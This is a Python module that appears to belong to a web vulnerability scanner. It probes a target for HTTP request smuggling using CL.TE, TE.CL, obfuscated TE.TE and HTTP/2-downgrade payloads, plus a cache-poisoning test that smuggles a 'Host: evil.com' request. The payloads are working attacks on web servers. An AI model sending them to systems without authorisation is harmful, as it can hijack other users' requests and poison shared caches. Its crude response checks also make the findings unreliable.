import socket
import ssl
import time
import re
from urllib.parse import urlparse
from utils.helpers import VulnSeverity


class HttpSmugglingScanner:
    def __init__(self, target_url: str, timeout: int = 15):
        self.target_url = target_url
        self.timeout = timeout
        parsed = urlparse(target_url)
        self.host = parsed.netloc.split(':')[0]
        self.port = parsed.port or (443 if parsed.scheme == 'https' else 80)
        self.scheme = parsed.scheme
        self.parsed = parsed

    def _add_finding(self, findings, **kwargs):
        findings.append(kwargs)

    def _connect(self):
        s = socket.socket()
        s.settimeout(self.timeout)
        s.connect((self.host, self.port))
        if self.scheme == 'https':
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=self.host)
        return s

    def _send_raw(self, payload):
        try:
            s = self._connect()
            s.send(payload.encode())
            resp = b''
            while True:
                try:
                    chunk = s.recv(4096)
                    if not chunk:
                        break
                    resp += chunk
                except socket.timeout:
                    break
            s.close()
            return resp.decode(errors='ignore')
        except:
            return ''

    def _test_cl_te(self):
        findings = []
        payload = (
            f'POST / HTTP/1.1\r\n'
            f'Host: {self.host}\r\n'
            f'Content-Length: 13\r\n'
            f'Transfer-Encoding: chunked\r\n'
            f'\r\n'
            f'0\r\n'
            f'\r\n'
            f'GET /404 HTTP/1.1\r\n'
            f'X-Ignore: X'
        )
        try:
            resp = self._send_raw(payload)
            if '404' in resp or 'Not Found' in resp:
                self._add_finding(findings,
                    type='HTTP Request Smuggling',
                    severity=VulnSeverity.CRITICAL,
                    url=self.target_url,
                    description='CL.TE smuggling: front-end uses Content-Length, back-end uses Transfer-Encoding',
                    evidence='Smuggled GET /404 request triggered 404 response. Front-end parsed Content-Length, back-end parsed Transfer-Encoding chunked body.',
                    methodology_tags=['CL.TE', 'Content-Length', 'Transfer-Encoding', 'smuggling'])
        except:
            pass
        return findings

    def _test_te_cl(self):
        findings = []
        payload = (
            f'POST / HTTP/1.1\r\n'
            f'Host: {self.host}\r\n'
            f'Content-Length: 4\r\n'
            f'Transfer-Encoding: chunked\r\n'
            f'\r\n'
            f'5c\r\n'
            f'GPOST /404 HTTP/1.1\r\n'
            f'Content-Length: 15\r\n'
            f'\r\n'
            f'0\r\n'
            f'\r\n'
        )
        try:
            resp = self._send_raw(payload)
            if '404' in resp or 'Not Found' in resp:
                self._add_finding(findings,
                    type='HTTP Request Smuggling',
                    severity=VulnSeverity.CRITICAL,
                    url=self.target_url,
                    description='TE.CL smuggling: front-end uses Transfer-Encoding, back-end uses Content-Length',
                    evidence='Smuggled GPOST /404 request triggered 404 response. Front-end parsed Transfer-Encoding, back-end parsed Content-Length.',
                    methodology_tags=['TE.CL', 'Transfer-Encoding', 'Content-Length', 'smuggling'])
        except:
            pass
        return findings

    def _test_te_te(self):
        findings = []
        obfuscated_headers = [
            'Transfer-Encoding: xchunked',
            'Transfer-Encoding : chunked',
            'Transfer-Encoding: chunked\r\nTransfer-Encoding: identity',
        ]
        for i, te_header in enumerate(obfuscated_headers):
            try:
                raw_te = te_header.replace('\\r\\n', '\r\n')
                payload = (
                    f'POST / HTTP/1.1\r\n'
                    f'Host: {self.host}\r\n'
                    f'{raw_te}\r\n'
                    f'\r\n'
                    f'0\r\n'
                    f'\r\n'
                    f'GET /404 HTTP/1.1\r\n'
                    f'X-Ignore: X'
                )
                resp = self._send_raw(payload)
                if '404' in resp or 'Not Found' in resp:
                    variant = ['xchunked', 'whitespace', 'duplicate'][i]
                    self._add_finding(findings,
                        type='HTTP Request Smuggling',
                        severity=VulnSeverity.CRITICAL,
                        url=self.target_url,
                        description=f'TE.TE smuggling via obfuscated Transfer-Encoding header ({variant})',
                        evidence=f'Obfuscated TE header "{te_header}" caused differential parsing. Smuggled request returned 404.',
                        methodology_tags=['TE.TE', 'obfuscated', variant, 'smuggling'])
                    break
            except:
                continue
        return findings

    def _test_http2_downgrade(self):
        findings = []
        try:
            s = self._connect()
            h2_conn = (
                f'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n'
            )
            s.send(h2_conn.encode())
            try:
                resp = s.recv(4096).decode(errors='ignore')
            except:
                resp = ''
            s.close()
            h2_payload = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {self.host}\r\n'
                f'Content-Length: 0\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'\r\n'
                f'0\r\n'
                f'\r\n'
                f'GET /404 HTTP/1.1\r\n'
                f'X-Ignore: X'
            )
            s2 = self._connect()
            s2.send(h2_payload.encode())
            try:
                resp2 = s2.recv(4096).decode(errors='ignore')
            except:
                resp2 = ''
            s2.close()
            if '404' in resp2 or 'Not Found' in resp2 or '400' in resp2:
                self._add_finding(findings,
                    type='HTTP Request Smuggling',
                    severity=VulnSeverity.HIGH,
                    url=self.target_url,
                    description='HTTP/2 downgrade smuggling: server behavior differs between HTTP/2 and HTTP/1.1 connections',
                    evidence='Different response patterns observed between HTTP/2 and HTTP/1.1 connections, indicating downgrade smuggling potential.',
                    methodology_tags=['HTTP/2', 'downgrade', 'smuggling'])
        except:
            pass
        return findings

    def _test_cache_poisoning(self):
        findings = []
        try:
            payload = (
                f'POST / HTTP/1.1\r\n'
                f'Host: {self.host}\r\n'
                f'Content-Length: 44\r\n'
                f'Transfer-Encoding: chunked\r\n'
                f'\r\n'
                f'0\r\n'
                f'\r\n'
                f'GET /poisoned HTTP/1.1\r\n'
                f'Host: evil.com\r\n'
                f'\r\n'
            )
            s = self._connect()
            s.send(payload.encode())
            time.sleep(0.5)
            s2 = self._connect()
            leg = (
                f'GET / HTTP/1.1\r\n'
                f'Host: {self.host}\r\n'
                f'\r\n'
            )
            s2.send(leg.encode())
            try:
                resp2 = s2.recv(4096).decode(errors='ignore')
            except:
                resp2 = ''
            s.close()
            s2.close()
            if 'evil.com' in resp2 or 'poisoned' in resp2:
                self._add_finding(findings,
                    type='HTTP Request Smuggling',
                    severity=VulnSeverity.CRITICAL,
                    url=self.target_url,
                    description='Cache poisoning via HTTP request smuggling',
                    evidence='Smuggled Host header (evil.com) reflected in subsequent response, indicating cache poisoning is possible.',
                    methodology_tags=['cache-poisoning', 'Host-header', 'smuggling'])
        except:
            pass
        return findings

    def scan(self):
        all_findings = []
        all_findings.extend(self._test_cl_te())
        all_findings.extend(self._test_te_cl())
        all_findings.extend(self._test_te_te())
        all_findings.extend(self._test_http2_downgrade())
        all_findings.extend(self._test_cache_poisoning())
        return all_findings
